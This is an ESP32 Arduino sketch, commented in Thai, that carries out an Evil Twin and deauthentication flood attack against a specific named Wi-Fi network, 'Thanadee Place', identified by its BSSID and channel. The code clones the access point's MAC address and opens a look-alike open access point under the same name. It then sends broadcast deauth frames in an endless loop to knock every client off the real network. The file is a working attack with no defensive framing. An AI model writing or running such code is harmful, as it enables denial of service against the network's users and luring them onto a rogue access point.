#include <WiFi.h>
#include "esp_wifi.h"

// === ข้อมูล AP จริง ===
const char* targetSSID = "Thanadee Place";
uint8_t targetBSSID[6] = {0x3C, 0x52, 0xA1, 0x4D, 0xBC, 0xA2};  // BSSID ที่ให้มา
int targetChannel = 11;


// === Packet Deauth แบบ Broadcast ===
uint8_t deauthPacket[26] = {
  0xC0, 0x00, 0x3A, 0x01,
  0xff, 0xff, 0xff, 0xff, 0xff, 0xff,  // Receiver: broadcast
  0x00, 0x00, 0x00, 0x00, 0x00, 0x00,  // Transmitter: AP (จะ set ด้านล่าง)
  0x00, 0x00, 0x00, 0x00, 0x00, 0x00,  // BSSID: AP (จะ set ด้านล่าง)
  0x00, 0x00, 0x07, 0x00               // Reason code = 7
};

void sendBroadcastDeauth() {
  esp_wifi_set_channel(targetChannel, WIFI_SECOND_CHAN_NONE);
  memcpy(&deauthPacket[10], targetBSSID, 6); // Transmitter
  memcpy(&deauthPacket[16], targetBSSID, 6); // BSSID

  for (int i = 0; i < 300; i++) {  // ยิงรัวๆ
    esp_wifi_80211_tx(WIFI_IF_STA, deauthPacket, sizeof(deauthPacket), false);
    delay(0);
  }
  Serial.println("[+] Deauth sent to broadcast (ทุก client)");
}

void setESP32MacToTargetBSSID() {
  esp_err_t result = esp_wifi_set_mac(WIFI_IF_AP, targetBSSID);
  if (result == ESP_OK) {
    Serial.println("[*] Set MAC ของ ESP32 ให้เหมือน AP จริงสำเร็จ");
  } else {
    Serial.printf("[!] ตั้ง MAC ไม่สำเร็จ: %d\n", result);
  }
}

void setup() {
  Serial.begin(115200);
  Serial.println("🔧 เริ่มทำ Evil Twin + Deauth Flood...");

  WiFi.mode(WIFI_MODE_APSTA);  // ทำ AP + STA พร้อมกัน
  setESP32MacToTargetBSSID();

  bool apStarted = WiFi.softAP(targetSSID, NULL, targetChannel, 0, 4);
  if (apStarted) {
    Serial.printf("[*] Evil Twin AP Started: SSID=%s CH=%d\n", targetSSID, targetChannel);
  } else {
    Serial.println("[!] ไม่สามารถเปิด AP ได้");
  }

  esp_wifi_set_channel(targetChannel, WIFI_SECOND_CHAN_NONE);
}

void loop() {
  sendBroadcastDeauth();  // ยิง deauth ไปเรื่อยๆ
}
